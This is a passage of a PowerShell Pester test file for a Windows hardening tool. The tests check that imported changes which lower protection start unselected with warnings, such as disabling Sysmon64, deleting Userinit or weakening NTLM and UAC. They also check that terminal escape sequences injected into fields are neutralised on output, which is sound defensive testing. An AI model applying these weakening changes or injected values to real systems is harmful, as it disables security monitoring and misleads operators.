        function script:Get-FilePlan($Record) { $plan = @(New-PlPlanFromJournal -Records @($Record) -Mode Replay -SourceFile 'C:\Temp\other.jsonl'); return $plan[0] }
        function script:New-Dw($Data) { [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = $Data } }
        function script:Write-TestProfile {
            param([string]$Id, [string]$Mode)
            $p = Join-Path $TestDrive ([guid]::NewGuid().ToString('N') + '.json')
            return (Save-PlProfile -Data (New-PlProfileData -Name 'theirs' -Description 'from somewhere' -CheckIds @($Id) -Mode $Mode) -Path $p)
        }
        $script:Winlogon = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
    }
    BeforeEach {
        Initialize-PlState
        $script:Pl.JournalPath = Join-Path $TestDrive 'changes.jsonl'
        $script:Now = $null
        # This PC has no policy for Remote Desktop, which would decide instead of the local value.
        Mock Get-PlTargetState { if ([string]$Target.path -like '*\Policies\*\Terminal Services') { return [pscustomobject]@{ Exists = $false; KeyExists = $false; Type = ''; Data = $null } }; $script:Now }
        Mock Write-Warning { return }
    }
    It 'starts <What> unticked and says why' -ForEach @(
        @{ What = 'UAC set to elevate without asking, on a PC where the check fails already'; Id = 'PRIV-UACADMIN'; Now = 5; Then = 0; Says = '*PRIV-UACADMIN would not pass after this change*' }
        @{ What = 'an old LAN Manager level'; Id = 'NET-NTLMV2'; Now = 3; Then = 0; Says = '*NET-NTLMV2 would not pass after this change*' }
    ) {
        $t = Get-TestTarget -Id $Id
        $script:Now = New-Dw $Now
        $p = Get-FilePlan (New-FileRecord -Target $t -After @{ Exists = $true; Type = 'DWord'; Data = $Then } -CheckId $Id)
        $p.Include | Should -BeFalse
        $p.Note | Should -BeLike ('LOWERS PROTECTION, not selected: ' + $Says)
        # Our own journal is another matter: it asks for nothing the person at this PC did not do before.
        $own = @(New-PlPlanFromJournal -Records @((New-FileRecord -Target $t -After @{ Exists = $true; Type = 'DWord'; Data = $Then } -CheckId $Id -Computer (Get-PlOsInfo).ComputerName)) -Mode Replay)[0]
        $own.Include | Should -BeTrue
    }
    It 'leaves a row ticked whose result passes' {
        $t = Get-TestTarget -Id 'PRIV-UACADMIN'
        $script:Now = New-Dw 5
        $p = Get-FilePlan (New-FileRecord -Target $t -After @{ Exists = $true; Type = 'DWord'; Data = $t.rec } -CheckId 'PRIV-UACADMIN')
        $p.Include | Should -BeTrue -Because $p.Note
        $p.Note | Should -Not -BeLike 'LOWERS PROTECTION*'
    }
    It 'starts a row unticked that <What>' -ForEach @(
        @{ What = 'disables a service'; Target = @{ kind = 'Service'; name = 'Sysmon64' }; Now = @{ Exists = $true; Start = 'Automatic'; Status = 'Running' }; Then = @{ Exists = $true; Start = 'Disabled'; Status = 'Stopped' }; Says = 'Disables a service that is enabled now.' }
        @{ What = 'sets a service to manual'; Target = @{ kind = 'Service'; name = 'Sysmon64' }; Now = @{ Exists = $true; Start = 'Automatic'; Status = 'Running' }; Then = @{ Exists = $true; Start = 'Manual' }; Says = 'Stops a service from starting with Windows.' }
        @{ What = 'disables a task'; Target = @{ kind = 'Task'; path = '\Vendor\'; name = 'Update' }; Now = @{ Exists = $true; Enabled = $true }; Then = @{ Exists = $true; Enabled = $false }; Says = 'Disables a scheduled task that is enabled now.' }
        @{ What = 'deletes Userinit'; Target = @{ kind = 'Registry'; path = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'; name = 'Userinit'; type = 'String' }; Now = @{ Exists = $true; Type = 'String'; Data = 'C:\Windows\system32\userinit.exe,' }; Then = @{ Exists = $false }; Says = 'Deletes a value that Windows needs when somebody signs in.' }
    ) {
        $script:Now = [pscustomobject]$Now
        $rec = New-FileRecord -Target ([pscustomobject]$Target) -After $Then
        $p = Get-FilePlan $rec
        $p.Include | Should -BeFalse
        $p.Note | Should -BeLike ('LOWERS PROTECTION, not selected: ' + $Says + '*')
        # The same step from the list of this PC is what the user chose: no warning, as before.
        Get-PlWeakeningNote -Target ([pscustomobject]$Target) -Before $script:Now -Desired ([pscustomobject]$Then) -CheckId '' | Should -BeExactly ''
    }
    It 'still ticks a row that deletes an autostart entry' {
        $script:Now = [pscustomobject]@{ Exists = $true; Type = 'String'; Data = 'x.exe' }
        $p = Get-FilePlan (New-FileRecord -Target ([pscustomobject]@{ kind = 'Registry'; path = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'; name = 'x'; type = 'String' }) -After @{ Exists = $false })
        $p.Include | Should -BeTrue -Because $p.Note
    }
    It 'does not write another registry type without a word' {
        $t = Get-TestTarget -Id 'NET-LLMNR'
        $script:Now = New-Dw 1
        $p = Get-FilePlan (New-FileRecord -Target $t -After @{ Exists = $true; Type = 'String'; Data = '0' } -CheckId 'NET-LLMNR')
        $p.Include | Should -BeFalse
        $p.Note | Should -BeLike 'LOWERS PROTECTION, not selected: *registry type String, and its type is DWord*'
        # The two text types are read alike, and a file that names no type is no better than one with a wrong type.
        $i = [pscustomobject]@{ kind = 'Registry'; path = 'HKLM\x'; name = 'y'; type = 'String' }
        Get-PlFileTypeNote -Target $i -Desired ([pscustomobject]@{ Exists = $true; Type = 'ExpandString'; Data = '1' }) | Should -BeExactly ''
        Get-PlFileTypeNote -Target $i -Desired ([pscustomobject]@{ Exists = $true; Type = 'DWord'; Data = 1 }) | Should -BeLike '*type DWord, and its type is String*'
        Get-PlFileTypeNote -Target $i -Desired ([pscustomobject]@{ Exists = $true; Data = 1 }) | Should -BeLike '*type none, and its type is String*'
        Get-PlFileTypeNote -Target $i -Desired ([pscustomobject]@{ Exists = $false }) | Should -BeExactly ''
        # The original value of this PC goes back with the type it had.
        $own = New-FileRecord -Target $t -After @{ Exists = $true; Type = 'DWord'; Data = 0 } -CheckId 'NET-LLMNR' -Computer (Get-PlOsInfo).ComputerName
        $own.Entry.before = [pscustomobject]@{ Exists = $true; Type = 'String'; Data = '1' }
        @(New-PlPlanFromJournal -Records @($own) -Mode Restore)[0].Include | Should -BeTrue
    }
    It 'takes the check of a row from the setting, not from the file' {
        $script:Now = [pscustomobject]@{ Exists = $true; Start = 'Automatic'; Status = 'Running' }
        $rec = New-FileRecord -Target ([pscustomobject]@{ kind = 'Service'; name = 'Sysmon64' }) -After @{ Exists = $true; Start = 'Disabled' } -CheckId 'NET-LLMNR' -Title 'Turn off LLMNR'
        $p = Get-FilePlan $rec
        $p.CheckId | Should -BeExactly ''
        $s = Select-PlPlanItems -Items @($p) -Include @('NET-LLMNR')
        $p.Include | Should -BeFalse
        @($s.Unmatched) | Should -Contain 'NET-LLMNR'
        $script:Now = New-Dw 1
        $q = Get-FilePlan (New-FileRecord -Target (Get-TestTarget -Id 'NET-LLMNR') -After @{ Exists = $true; Type = 'DWord'; Data = 0 } -CheckId 'PRIV-UACADMIN' -Title 'something else' -Computer ('PC' + [char]27 + '[31m'))
        $q.CheckId | Should -BeExactly 'NET-LLMNR'
        $q.Title | Should -BeExactly ([string](Get-PlCheckById 'NET-LLMNR').title)
        $q.Source | Should -Match 'PC<U\+001B>'
        # In our own journal an inventory action keeps the check it was recorded with.
        $script:Now = [pscustomobject]@{ Exists = $true; Start = 'Automatic'; Status = 'Running' }
        $own = New-FileRecord -Target ([pscustomobject]@{ kind = 'Service'; name = 'Sysmon64' }) -After @{ Exists = $true; Start = 'Disabled' } -CheckId 'PERS-SERVICES' -Computer (Get-PlOsInfo).ComputerName
        @(New-PlPlanFromJournal -Records @($own) -Mode Replay)[0].CheckId | Should -BeExactly 'PERS-SERVICES'
    }
    It 'warns about a profile in Off or Default mode, and starts the rows of a profile file unticked' {
        Mock Test-PlApplies { [pscustomobject]@{ Applies = $true; Reason = '' } }
        $t = Get-TestTarget -Id 'RA-RDP'
        $script:Now = New-Dw 1
        $rec = Write-TestProfile -Id 'RA-RDP' -Mode 'Off'
        $p = @(New-PlProfilePlan -Profile $rec)
        $p.Count | Should -Be 1
        $p[0].Include | Should -BeFalse
        $p[0].Note | Should -BeLike 'LOWERS PROTECTION, not selected: RA-RDP passes now and would not afterwards. Tick it to apply anyway.*'
        # The hardening text says that Remote Desktop stops working: here the opposite happens.
        $p[0].Note | Should -Not -BeLike ('*' + [string](Get-PlCheckById 'RA-RDP').impactNote + '*')
        $p[0].SideEffects | Should -BeExactly 'Sets the state this check has for "off". What the recommended setting protects against applies again, and its side effects go away.'
        $p[0].Tip | Should -Not -BeLike '*Before you apply*'
        $rec.BuiltIn = $true
        (@(New-PlProfilePlan -Profile $rec)[0]).Include | Should -BeTrue
    }
    It 'keeps a row ticked that the user asked for (<What>), with the warning' -ForEach @(@{ What = 'the box in the window or -ToggleOff'; Way = 'toggle' }, @{ What = '-Mode'; Way = 'mode' }) {
        Mock Test-PlApplies { [pscustomobject]@{ Applies = $true; Reason = '' } }
        $script:Now = New-Dw 1
        $chk = Get-PlCheckById 'RA-RDP'
        if ($Way -eq 'toggle') { $p = @(New-PlTogglePlan -Toggle ([string]$chk.toggle) -On $false) } else { $p = @(New-PlPlan -CheckIds @('RA-RDP') -Mode Off) }
        $p.Count | Should -Be 1
        $p[0].Include | Should -BeTrue
        $p[0].Note | Should -BeLike 'LOWERS PROTECTION: RA-RDP passes now and would not afterwards.*'
        $script:Now = New-Dw 0
        $h = @(New-PlPlan -CheckIds @('RA-RDP') -Mode Recommended)
        $h[0].Note | Should -Not -BeLike 'LOWERS PROTECTION*'
        $h[0].SideEffects | Should -BeExactly ([string]$chk.effects)
    }
    It 'writes out hidden characters of a file on the command line' {
        $esc = [string][char]27
        $script:Out = New-Object System.Collections.Generic.List[string]
        Mock Write-Host { $script:Out.Add([string]$Object) }
        $it = [pscustomobject]@{ Include = $true; CanApply = $true; Blocked = $false; Note = ''; Reboot = $false; Reversible = $true; Impact = 'None'; CheckId = ('A' + $esc); Location = ('L' + $esc); BeforeText = ('B' + $esc); AfterText = ('C' + $esc); SideEffects = ('S' + $esc); Status = 'Applied'; Message = ('M' + $esc); VerifiedText = ('V' + $esc) }
        Write-PlPlanPreview -Items @($it) -Title 't'
        Mock Invoke-PlPlan { [pscustomobject]@{ Batch = 'b'; Applied = 1; NotEffective = 0; Failed = 0; NoChange = 0; Skipped = 0; JournalFailed = $false; Reboot = $false; ReportPath = 'x'; ReportNote = '' } }
        [void](Invoke-PlCliApply -Items @($it) -Label 't')
        $script:Out -join "`n" | Should -Not -Match $esc
        foreach ($c in @('A', 'L', 'B', 'C', 'S', 'M', 'V')) { $script:Out -join "`n" | Should -BeLike ('*' + $c + '<U+001B>*') }
    }
}

Describe 'A comparison with a reference that could not read everything' {
    BeforeAll {
        function script:New-SnapEntry([string]$Area, [string]$Key, [string]$Value, [string]$CheckId = '') { [pscustomobject]@{ Area = $Area; Key = $Key.ToUpperInvariant(); Label = $Key; Value = $Value; CheckId = $CheckId } }
        function script:New-SnapRef([object[]]$Entries, [object[]]$Unread = @()) { [pscustomobject]@{ format = 1; computer = 'REF'; created = '2026-01-01'; elevated = $true; os = [pscustomobject]@{ Build = '1'; EditionId = 'Pro'; Caption = 'W'; DisplayVersion = 'x' }; areas = @($script:PlSnapshotAreas); unread = @($Unread); entries = @($Entries) } }
    }
    BeforeEach { Initialize-PlState; Mock Write-Warning { return } }
    It 'lists a setting that one side, or both, could not read as not compared' {
        $ref = New-SnapRef -Entries @((New-SnapEntry 'Setting' 'a' '(unreadable)'), (New-SnapEntry 'Setting' 'b' '1'), (New-SnapEntry 'EventLog' 'c' 'Enabled'), (New-SnapEntry 'Setting' 'd' '(unreadable)'), (New-SnapEntry 'StartupKey' 'e' 'x.exe'))
        $cur = @((New-SnapEntry 'Setting' 'a' '1'), (New-SnapEntry 'Setting' 'b' '2'), (New-SnapEntry 'EventLog' 'c' '(unreadable)'), (New-SnapEntry 'Setting' 'd' '(unreadable)'), (New-SnapEntry 'StartupKey' 'e' '(unreadable)'))
        $rows = @(Compare-PlSnapshot -Reference $ref -Entries $cur -Unread @())
        (@($rows | Where-Object { $_.Change -eq 'Not compared' } | ForEach-Object { $_.Key } | Sort-Object) -join ' ') | Should -BeExactly 'A C D'
        # A startup value can hold any text, this one too: that is a difference.
        (@($rows | Where-Object { $_.Change -eq 'Changed' } | ForEach-Object { $_.Key } | Sort-Object) -join ' ') | Should -BeExactly 'B E'
        $t = Get-PlDriftSummary -Reference $ref -Rows $rows -Unread @()
        $t | Should -BeLike '*2 changed, 0 only on this computer, 0 only in the reference.*'
        $t | Should -BeLike '*3 setting(s) are listed as "Not compared", because one of the two sides could not read them.*'
    }
    It 'does not report the values under a key that denies reading as removed or added, and still compares the rest' {
        $closed = @([ordered]@{ area = 'Policy'; key = 'HKLM\SOFTWARE\Policies\Vendor'; why = 'access denied' })
        $all = @((New-SnapEntry 'Policy' 'Registry|HKLM\SOFTWARE\Policies\Vendor|v' '1'), (New-SnapEntry 'Policy' 'Registry|HKLM\SOFTWARE\Policies\Vendor\Sub|v' '1'), (New-SnapEntry 'Policy' 'Registry|HKLM\SOFTWARE\Policies\Vendor2|v' '1'))
        $rows = @(Compare-PlSnapshot -Reference (New-SnapRef -Entries $all) -Entries @() -Unread $closed)
        @($rows | ForEach-Object { $_.Change }) -join ',' | Should -BeExactly 'Only in reference,Not compared,Not compared'
        $rows[1].Current | Should -BeExactly '(not read)'
        $ref = New-SnapRef -Entries @() -Unread $closed
        $rows = @(Compare-PlSnapshot -Reference $ref -Entries $all -Unread @())
        @($rows | ForEach-Object { $_.Change }) -join ',' | Should -BeExactly 'Only here,Not compared,Not compared'
        $t = Get-PlDriftSummary -Reference $ref -Rows $rows -Unread @()
        $t | Should -Not -BeLike '*NOT COMPARED: Policy*'
        $t | Should -BeLike '*1 single key(s) could not be read when the reference was saved, for example HKLM\SOFTWARE\Policies\Vendor (access denied).*'
        # The list survives the file.
        @((ConvertFrom-PlJson -Json (ConvertTo-PlJson -InputObject $ref)).unread)[0].key | Should -BeExactly 'HKLM\SOFTWARE\Policies\Vendor'
    }
    It 'records which policy keys were not read, a key below the last level and a check whose settings cannot be listed' {
        Mock Get-PlTargetState { [pscustomobject]@{ Exists = $false } }
        Mock Get-PlCheckTargets { throw 'no adapters' } -ParameterFilter { [string]$Check.id -eq 'NET-LLMNR' }
        Mock Get-PlCheckTargets { @() }
        Mock Get-PlRegValues {
            if ($Path -like '*\Shut') { Add-PlRegUnread -Path $Path -ErrorRecord $null; return }
            [pscustomobject]@{ Name = 'v'; Type = 'DWord'; Data = 1; Expanded = 1 }
        }
        Mock Get-PlRegSubKeyNames {
            if ($Path -like '*\Shut') { Add-PlRegUnread -Path $Path -ErrorRecord $null; return }
            if ($Path -eq 'HKLM\SOFTWARE\Policies') { 'Shut' }
            if ($Path -like 'HKLM\SOFTWARE\Policies*') { 'd' }
        }
        foreach ($f in @('Get-PlServiceTable', 'Get-PlAuditTable', 'Get-PlSecPolTable', 'Get-PlMpPreference', 'Get-PlEventLogTable', 'Get-PlStartupItemEntries')) { Mock $f { throw 'not here' } }
        Mock Get-PlStartupEntries { Add-PlRegUnread -Path 'HKCU\Run' -ErrorRecord $null; [pscustomobject]@{ Entries = @(); Over = @() } }
        $e = @(Get-PlSnapshotEntries)
        @($e | Where-Object { $_.Area -eq 'Policy' }).Count | Should -BeGreaterThan 5
        $u = @(Get-PlSnapshotUnread)
        $keys = @($u | Where-Object { $_['key'] } | ForEach-Object { [string]$_['area'] + ' ' + [string]$_['key'] })
        $keys | Should -Contain 'Setting NET-LLMNR'
        $keys | Should -Contain 'StartupKey HKCU\Run'
        $keys | Should -Contain 'Policy HKLM\SOFTWARE\Policies\Shut'
        $keys | Should -Contain ('Policy HKLM\SOFTWARE\Policies' + ('\d' * 9))
        $keys.Count | Should -Be 4 -Because ($keys -join '; ')
        @($u | Where-Object { -not $_['key'] } | ForEach-Object { [string]$_['area'] }) | Should -Not -Contain 'Policy'
        # The settings of that check are in a reference saved where they could be listed.
        $rows = @(Compare-PlSnapshot -Reference (New-SnapRef -Entries @((New-SnapEntry 'Setting' 'x|y' '1' 'NET-LLMNR'))) -Entries @() -Unread $u)
        $rows[0].Change | Should -BeExactly 'Not compared'
    }
}

Describe 'States that could be recorded and not written back' {
    BeforeEach { Initialize-PlState; Mock Write-Warning { return } }
    It 'gives the bytes of a <Type> value back as one byte array (<What>)' -ForEach @(
        @{ Type = 'Binary'; What = 'three bytes'; Data = 'AQID'; Count = 3 }, @{ Type = 'Binary'; What = 'one byte'; Data = 'AQ=='; Count = 1 }, @{ Type = 'Binary'; What = 'no bytes'; Data = ''; Count = 0 }
        @{ Type = 'None'; What = 'three bytes'; Data = 'AQID'; Count = 3 }, @{ Type = 'None'; What = 'no bytes'; Data = ''; Count = 0 }
    ) {
        # RegistryKey.SetValue takes a byte array for these types. An array that a function returns arrives taken apart.
        $v = ConvertFrom-PlRegData -Type $Type -Data $Data
        , $v | Should -BeOfType ([byte[]])
        $v.Length | Should -Be $Count
        $back = ConvertTo-PlRegData -Type $Type -Data $v
        $back | Should -BeExactly $Data
    }
    It 'writes a value of type <Type> back to the registry' -Skip:($env:OS -ne 'Windows_NT') -ForEach @(@{ Type = 'Binary'; Data = 'AQID' }, @{ Type = 'Binary'; Data = 'AQ==' }, @{ Type = 'None'; Data = 'AQID' }, @{ Type = 'None'; Data = '' }) {
        $path = 'HKCU\SOFTWARE\Palisade-Test-' + [guid]::NewGuid().ToString('N')
        try {
            Set-PlRegState -Path $path -Name 'v' -Desired ([pscustomobject]@{ Exists = $true; Type = $Type; Data = $Data })
            $s = Get-PlRegState -Path $path -Name 'v'
            $s.Type | Should -BeExactly $Type
            [string]$s.Data | Should -BeExactly $Data
        }
        finally { Remove-Item -LiteralPath ('Registry::HKEY_CURRENT_USER\' + $path.Substring(5)) -Recurse -Force -ErrorAction SilentlyContinue }
    }
    It 'says what kind of value it is, and does not promise to undo a type that cannot be written' {
        Format-PlRegState -State ([pscustomobject]@{ Exists = $true; Type = 'None'; Data = 'AQID' }) | Should -BeExactly 'REG_NONE (base64 "AQID")'
        $odd = [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'Unknown'; Data = 'AQID' }
        Format-PlRegState -State $odd | Should -BeExactly 'unknown registry type (base64 "AQID")'
        $t = [pscustomobject]@{ kind = 'Registry'; path = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'; name = 'x'; type = 'String' }
        $gone = [pscustomobject]@{ Exists = $false }
        (New-PlPlanItem -Target $t -Before $odd -Desired $gone -Action 'Delete' -CheckId '' -Title 'x' -Source 'x').Reversible | Should -BeFalse
        $odd.Type = 'None'
        (New-PlPlanItem -Target $t -Before $odd -Desired $gone -Action 'Delete' -CheckId '' -Title 'x' -Source 'x').Reversible | Should -BeTrue
    }
    It 'puts back an attack surface reduction rule that was set to Not configured' {
        $script:Asr = $null
        function script:Add-MpPreference($AttackSurfaceReductionRules_Ids, $AttackSurfaceReductionRules_Actions, $ErrorAction) { $script:Asr = [string]$AttackSurfaceReductionRules_Actions }
        try { Set-PlAsrState -Id 'd4f940ab-401b-4efc-aadc-ad5f3c50688a' -Desired ([pscustomobject]@{ Exists = $true; Action = 5 }) }
        finally { Remove-Item -LiteralPath 'function:script:Add-MpPreference' -ErrorAction SilentlyContinue; Remove-Item -LiteralPath 'function:Add-MpPreference' -ErrorAction SilentlyContinue }
        $script:Asr | Should -BeExactly 'NotConfigured'
    }
}

# ---- 1.34.0 ----
Describe 'What a value that is not set means (1.34.0)' {
    It 'takes the value another program wrote when the policy is not set: <Id> with <Data> is <Want>' -ForEach @(
        @{ Id = 'RA-RDPTLS'; Name = 'MinEncryptionLevel'; Data = 1; Want = 'Fail' }
        @{ Id = 'RA-RDPTLS'; Name = 'MinEncryptionLevel'; Data = 3; Want = 'Pass' }
        @{ Id = 'RA-RDPTLS'; Name = 'MinEncryptionLevel'; Data = 4; Want = 'Pass' }
    ) {
        $t = @(@((Get-PlCatalog).checks | Where-Object { $_.id -eq $Id })[0].targets | Where-Object { $_.name -eq $Name })[0]
        $t.unset.path | Should -Not -BeNullOrEmpty
        $script:LocalData = $Data
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = $script:LocalData } }
        Test-PlTargetPass -Target $t -State ([pscustomobject]@{ Exists = $false; KeyExists = $false; Type = ''; Data = $null }) | Should -Be $Want
    }
    It 'plans and scans without elevation when the setting of the WinRM service may not be read' {
        $was = $script:Pl.IsAdmin
        try {
            $script:Pl.IsAdmin = $false
            Mock Write-PlLog { return }
            Mock Get-PlRegState {
                if ($Path -like '*\CurrentVersion\WSMAN\Service') { throw (New-Object System.Security.SecurityException('Requested registry access is not allowed.')) }
                [pscustomobject]@{ Exists = $false; KeyExists = $false; Type = ''; Data = $null }
            }
            $plan = @(New-PlPlan -CheckIds @('RA-WINRMAUTH') -Mode Recommended)
            @($plan | Where-Object { $_.Target.path -like '*\Service' }).Count | Should -Be 3
            @($plan | Where-Object { -not $_.Include }).Count | Should -Be 0
            $r = Invoke-PlCheck -Check (Get-PlCheckById 'RA-WINRMAUTH') -Inventory $null
            $r.Status | Should -Be 'Fail'
            $closed = @($r.Targets | Where-Object { $_.Status -eq 'NeedsAdmin' })
            $closed.Count | Should -Be 2
            $closed[0].Current | Should -BeLike '*could not be read*WSMAN\Service*'
            $script:Pl.IsAdmin = $true
            @((Invoke-PlCheck -Check (Get-PlCheckById 'RA-WINRMAUTH') -Inventory $null).Targets | Where-Object { $_.Status -eq 'Error' }).Count | Should -Be 2
        }
        finally { $script:Pl.IsAdmin = $was }
    }
    It 'does not call a value changed that Windows Setup may have written' {
        Mock Get-PlRegState {
            if ($Path -like '*\WinStations\RDP-Tcp') { return [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = 2 } }
            [pscustomobject]@{ Exists = $false; KeyExists = $false; Type = ''; Data = $null }
        }
        $c = Get-PlCheckById 'RA-RDPTLS'
        $rows = (Invoke-PlCheck -Check ([pscustomobject]@{ id = $c.id; title = $c.title; cat = $c.cat; severity = $c.severity; targets = $c.targets }) -Inventory $null).Targets
        $rows[0].DefaultState | Should -Be 'Unknown'
        $rows[1].DefaultState | Should -Be 'Default'
    }
    It 'reads a DWORD of 0x80000000 or more as the large number it is' {
        $t = [pscustomobject]@{ kind = 'Registry'; path = 'HKLM\SOFTWARE\x'; name = 'v'; type = 'DWord'; rec = 1024; cmp = 'ge' }
        Test-PlTargetPass -Target $t -State (New-TestReg -Data (-1)) | Should -Be 'Pass'
        $t.cmp = 'le'
        Test-PlTargetPass -Target $t -State (New-TestReg -Data (-1)) | Should -Be 'Fail'
        Test-PlTargetPass -Target $t -State (New-TestReg -Data 512) | Should -Be 'Pass'
    }
}

Describe 'Hardening adds flags and takes none away (1.34.0)' {
    It 'keeps auditing the successes when a check asks for failures' {
        $t = [pscustomobject]@{ kind = 'Audit'; guid = '{0CCE923F-69AE-11D9-BED3-505054503030}'; sub = 'x'; cmp = 'bits'; rec = 2 }
        $want = Get-PlDesiredState -Target $t -Mode 'Recommended'
        [int](Resolve-PlDesiredType -Target $t -Before ([pscustomobject]@{ Exists = $true; Value = 1 }) -Desired $want).Value | Should -Be 3
        [int](Resolve-PlDesiredType -Target $t -Before ([pscustomobject]@{ Exists = $true; Value = 0 }) -Desired $want).Value | Should -Be 2
        [int](Resolve-PlDesiredType -Target $t -Before ([pscustomobject]@{ Exists = $true; Value = 3 }) -Desired $want).Value | Should -Be 3
    }
    It 'leaves a value that is not the recommended one alone, the Windows default for example' {
        $t = [pscustomobject]@{ kind = 'Audit'; guid = '{0CCE923F-69AE-11D9-BED3-505054503030}'; sub = 'x'; cmp = 'bits'; rec = 2 }
        [int](Resolve-PlDesiredType -Target $t -Before ([pscustomobject]@{ Exists = $true; Value = 3 }) -Desired ([pscustomobject]@{ Exists = $true; Value = 1 })).Value | Should -Be 1
    }
    It 'keeps the other flags of the NTLM session security, and passes with them' {
        $t = @(@((Get-PlCatalog).checks | Where-Object { $_.id -eq 'NET-NTLMSEC' })[0].targets)[0]
        $t.cmp | Should -BeExactly 'bits'
        $want = Get-PlDesiredState -Target $t -Mode 'Recommended'
        $now = New-TestReg -Data 0x20080010
        Test-PlTargetPass -Target $t -State $now | Should -Be 'Pass'
        ConvertTo-PlUInt32Long (Resolve-PlDesiredType -Target $t -Before (New-TestReg -Data 0x10) -Desired $want).Data | Should -Be 0x20080010
    }
}

Describe 'Two states that differ in their last digits (1.34.0)' {
    It 'tells QWORD values apart that are the same as a double, and binary data of the type None' {
        $q = { param($v) [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'QWord'; Data = [long]$v } }
        $t = [pscustomobject]@{ kind = 'Registry'; path = 'HKLM\x'; name = 'v' }
        Test-PlStateEqual -Target $t -A (& $q 9007199254740993) -B (& $q 9007199254740992) | Should -BeFalse
        Test-PlStateEqual -Target $t -A (& $q 9007199254740993) -B (& $q 9007199254740993) | Should -BeTrue
        $n = { param($v) [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'None'; Data = $v } }
        Test-PlStateEqual -Target $t -A (& $n 'AAEC') -B (& $n 'aaec') | Should -BeFalse
    }
}

Describe 'Services that are stopped, disabled and started (1.34.0)' {
    BeforeEach {
        $script:Did = New-Object System.Collections.Generic.List[string]
        Mock Get-PlSystemTool { $Name }
        Mock Invoke-PlNative { $script:Did.Add(($Arguments -join ' ')); [pscustomobject]@{ ExitCode = 0; Output = @() } }
        Mock Start-Service { $script:Did.Add('start ' + $Name) }
        Mock Stop-Service { $script:Did.Add('stop ' + $Name) }
        Mock Get-PlRunningDependents { @() }
    }
    It 'writes the start type before the service is stopped, so that one that does not stop stays off after a restart' {
        Mock Stop-Service { throw 'does not answer' }
        { Set-PlServiceState -Name 'Svc' -Desired ([pscustomobject]@{ Exists = $true; Start = 'Disabled'; Status = 'Stopped' }) } | Should -Throw '*does not answer*'
        $script:Did -join '; ' | Should -BeExactly 'config Svc start= disabled'
    }
    It 'starts a service that has to run and be disabled, and disables it also when the start fails' {
        $want = [pscustomobject]@{ Exists = $true; Start = 'Disabled'; Status = 'Running' }
        Set-PlServiceState -Name 'Svc' -Desired $want
        $script:Did -join '; ' | Should -BeExactly 'config Svc start= demand; start Svc; config Svc start= disabled'
        $script:Did.Clear()
        Mock Start-Service { throw 'no' }
        { Set-PlServiceState -Name 'Svc' -Desired $want } | Should -Throw 'no'
        $script:Did[-1] | Should -BeExactly 'config Svc start= disabled'
    }
    It 'refuses a start type it does not know before anything is changed' {
        { Set-PlServiceState -Name 'Svc' -Desired ([pscustomobject]@{ Exists = $true; Start = 'Sometimes'; Status = 'Stopped' }) } | Should -Throw '*Unsupported start type*'
        $script:Did.Count | Should -Be 0
    }
}

Describe 'The order in which a plan is applied (1.34.0)' {
    BeforeAll {
        function script:New-TestSvcItem([string]$Name, [string]$Status) { [pscustomobject]@{ Kind = 'Service'; Target = [pscustomobject]@{ kind = 'Service'; name = $Name }; Before = $null; After = [pscustomobject]@{ Exists = $true; Status = $Status; Start = 'Disabled' } } }
        function script:New-TestSecItem([string]$Key, $Before, $After) { [pscustomobject]@{ Kind = 'SecPol'; Target = [pscustomobject]@{ kind = 'SecPol'; key = $Key }; Before = [pscustomobject]@{ Exists = ($null -ne $Before); Value = $Before }; After = [pscustomobject]@{ Exists = $true; Value = $After } } }
        function script:Get-TestOrder([object[]]$Items) {
            $l = New-Object System.Collections.Generic.List[object]
            foreach ($i in $Items) { $l.Add($i) }
            Set-PlApplyOrder -Items $l
            return ((@($l | ForEach-Object { if ($_.Kind -eq 'SecPol') { $_.Target.key } elseif ($_.Kind -eq 'Service') { $_.Target.name } else { $_.Kind } })) -join ',')
        }
        # C needs B, and B needs A.
        $script:NeededBy = @{ A = @('B', 'C'); B = @('C'); C = @() }
        $script:NeedsOf = @{ A = @(); B = @('A'); C = @('B') }
    }
    It 'stops the services that need another one first, and starts them last' {
        Mock Get-PlServiceLinks { if ($Needs) { $script:NeedsOf[$Name] } else { $script:NeededBy[$Name] } }
        $x = [pscustomobject]@{ Kind = 'Registry' }
        Get-TestOrder @((New-TestSvcItem 'A' 'Stopped'), $x, (New-TestSvcItem 'B' 'Stopped'), (New-TestSvcItem 'C' 'Stopped')) | Should -BeExactly 'C,Registry,B,A'
        Get-TestOrder @((New-TestSvcItem 'C' 'Running'), (New-TestSvcItem 'B' 'Running'), $x, (New-TestSvcItem 'A' 'Running')) | Should -BeExactly 'A,B,Registry,C'
        Get-TestOrder @((New-TestSvcItem 'B' 'Stopped'), (New-TestSvcItem 'D' 'Stopped')) | Should -BeExactly 'B,D'
    }
    It 'takes a Defender policy away before it writes the preferences the policy overrides' {
        $pref = { param([string]$Kind, [string]$Name) [pscustomobject]@{ Kind = $Kind; Key = $Kind + '|' + $Name; Target = [pscustomobject]@{ kind = $Kind; name = $Name }; After = [pscustomobject]@{ Exists = $true; Value = 0 } } }
        $reg = { param([string]$Name, [bool]$Exists, [string]$Path = 'HKLM\Software\Policies\Microsoft\Windows Defender\MpEngine') [pscustomobject]@{ Kind = 'Registry'; Key = $Path + '|' + $Name; Target = [pscustomobject]@{ kind = 'Registry'; path = $Path; name = $Name }; After = [pscustomobject]@{ Exists = $Exists; Data = 1 } } }
        $order = {
            param([object[]]$Rows)
            $l = New-Object System.Collections.Generic.List[object]
            foreach ($r in $Rows) { $l.Add($r) }
            Set-PlApplyOrder -Items $l
            (@($l | ForEach-Object { $_.Target.name })) -join ','
        }
        $far = 'HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR\Rules'
        # An undo: the two policies go first, in their own order; what is not a policy of Defender stays.
